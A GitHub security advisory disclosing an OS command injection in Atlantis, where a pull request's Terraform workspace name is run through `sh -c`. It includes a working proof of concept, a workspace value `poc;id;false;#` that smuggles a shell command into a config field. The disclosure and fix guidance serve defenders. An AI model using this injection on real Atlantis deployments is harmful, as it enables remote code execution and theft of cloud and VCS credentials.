---
id: "ghsa-rjh2-4xgw-p2hj"
title: "GHSA-rjh2-4xgw-p2hj: Atlantis: OS command injection through PR-controlled Terraform workspace enables RCE during plan"
aliases:
  - "GHSA-rjh2-4xgw-p2hj"
  - "CVE-2026-116676"
order: 79738972
ghsa:
  id: "GHSA-rjh2-4xgw-p2hj"
  severity: "HIGH"
  published: "2026-10-27T21:04:50Z"
  modified: "2026-10-27T21:04:50Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/runatlantis/atlantis"
  cwes:
    - "CWE-78"
---

# GHSA-rjh2-4xgw-p2hj: Atlantis: OS command injection through PR-controlled Terraform workspace enables RCE during plan

| Field | Value |
| --- | --- |
| Advisory | GHSA-rjh2-4xgw-p2hj |
| Aliases | CVE-2026-116676 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-78](https://cwe.mitre.org/data/definitions/78.html) |
| Published | 2026-10-27T21:04:50Z |
| Modified | 2026-10-27T21:04:50Z |
| Reviewed by GitHub | 2026-10-27T21:04:50Z |
| Published by NVD | 2026-10-27T18:17:35Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/runatlantis/atlantis | introduced 0.4.0, fixed 0.47.1 | \<= 0.47.0 |

## Details

##### Summary

Atlantis passes the Terraform `workspace` value from a pull request's `atlantis.yaml` into a shell command without quoting or escaping it.

A contributor whose pull request is eligible for an Atlantis plan can include shell metacharacters in the workspace name and execute arbitrary commands as the Atlantis service account. This does not require custom workflows, `allow_custom_workflows`, or permission to run `terraform apply`.

The executed command inherits the Atlantis process environment, which commonly contains cloud-provider, Terraform, and VCS credentials.

##### Details

Verified against current `upstream/main` commit `92ce5c51d1a050357e44df3535483425e59fa984` on August 13, 2026.

The vulnerable data flow is:

1. The PR-controlled project workspace is validated in [`server/core/config/raw/project.go`](https://github.com/runatlantis/atlantis/blob/92ce5c51d1a050357e44df3535483425e59fa984/server/core/config/raw/project.go#L139-L149).

   Validation rejects only `..`, `/`, and `\`. Shell metacharacters such as `;`, `#`, `$`, redirections, and whitespace remain permitted.

2. The workspace is passed directly as a Terraform command argument in [`server/core/runtime/workspace_step_runner_delegate.go`](https://github.com/runatlantis/atlantis/blob/92ce5c51d1a050357e44df3535483425e59fa984/server/core/runtime/workspace_step_runner_delegate.go#L86-L96):

   ```go
   []string{workspaceCmd, "select", ctx.Workspace}
   ```

3. Terraform arguments are concatenated into a single string using `strings.Join(args, " ")` in [`server/core/terraform/tfclient/terraform_client.go`](https://github.com/runatlantis/atlantis/blob/92ce5c51d1a050357e44df3535483425e59fa984/server/core/terraform/tfclient/terraform_client.go#L451-L468):

   ```go
   tfCmd := fmt.Sprintf("%s %s", binPath, strings.Join(args, " "))
   ```

4. The resulting string is executed through `sh -c` in [`server/core/terraform/tfclient/terraform_client.go`](https://github.com/runatlantis/atlantis/blob/92ce5c51d1a050357e44df3535483425e59fa984/server/core/terraform/tfclient/terraform_client.go#L416-L427):

   ```go
   cmd := exec.Command("sh", "-c", tfCmd)
   ```

Consequently, a workspace such as:

```text
poc;id;false;#
```

produces commands equivalent to:

```sh
terraform workspace select poc;id;false;#
terraform workspace new poc;id;false;#
```

`raw.Project.Validate()` was confirmed to return no error for this workspace value.

Atlantis documents that planning untrusted Terraform can already be dangerous because providers and external data sources execute code. The distinct issue here is that an ordinary project configuration field becomes shell source, bypassing the explicit `allow_custom_workflows` control and requiring no malicious provider, external data source, custom workflow, or apply operation.

The primary remediation should be to execute Terraform using an argument vector rather than constructing shell source—for example, `exec.Command(binaryPath, args...)`. Any required environment-variable expansion should be performed without invoking a shell. Strict workspace-name validation would also provide defense in depth.

##### PoC

Only reproduce this against a disposable Atlantis instance and test repository.

###### Preconditions

- Atlantis processes `atlantis.yaml` from the pull request branch.
- The pull request is eligible to run `atlantis plan`.
- For a fork pull request, the server must have `--allow-fork-prs` enabled. A same-repository branch does not require this flag.
- No custom workflows or apply permissions are required.

###### Repository contents

Create `main.tf`:

```hcl
terraform {
  required_version = ">= 1.0"
}
```

Create `atlantis.yaml`:

```yaml
version: 3
projects:
  - name: workspace-rce-poc
    dir: .
    workspace: "poc;id;false;#"
    autoplan:
      enabled: false
```

Open a pull request containing these files and comment:

```text
atlantis plan -p workspace-rce-poc
```

###### Expected result

Atlantis first runs `terraform workspace select`. The injected `false` causes that command invocation to return an error, so Atlantis retries using `terraform workspace new`.

On both attempts, the shell executes `id` as a separate command. The second failure includes the combined command output in the Atlantis error response, exposing output similar to:

```text
uid=1000(atlantis) gid=1000(atlantis) groups=1000(atlantis)
```

This demonstrates arbitrary shell-command execution without creating a custom workflow or reaching the apply phase.

The payload uses only `id` and `false` and does not access credentials, make network requests, or modify the host beyond Terraform potentially creating the disposable `poc` workspace.

##### Impact

This is an OS command injection vulnerability  resulting in remote code execution as the Atlantis service account.

Affected deployments are those that:

- Process pull-request-controlled `atlantis.yaml` project configuration; and
- Permit the attacker-controlled pull request to trigger an Atlantis plan.

Potential consequences include:

- Reading and exfiltrating cloud-provider, Terraform, and VCS credentials inherited from the Atlantis process.
- Accessing Terraform state, plan files, repository checkouts, caches, and other data available to the Atlantis user.
- Modifying files or binaries accessible to the service account.
- Making network requests using the Atlantis server's network identity.
- Pivoting into infrastructure accessible through the server's credentials or network placement.

For public repositories, arbitrary external contributors are directly exposed when `--allow-fork-prs` is enabled. Without fork PR support, the vulnerable population includes users able to create eligible same-repository pull requests and attackers controlling such accounts.

## References

- WEB: <https://github.com/runatlantis/atlantis/security/advisories/GHSA-rjh2-4xgw-p2hj>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-116676>
- WEB: <https://github.com/runatlantis/atlantis/pull/6792>
- WEB: <https://github.com/runatlantis/atlantis/commit/8dd22b4d0a9d7c129fdbf6a3398dd1c4cf8c3a59>
- WEB: <https://github.com/runatlantis/atlantis/commit/f04df0d53f0544d9eb6f5026dd8b74fbefd82ac8>
- PACKAGE: <https://github.com/runatlantis/atlantis>
- WEB: <https://github.com/runatlantis/atlantis/releases/tag/v0.47.1>
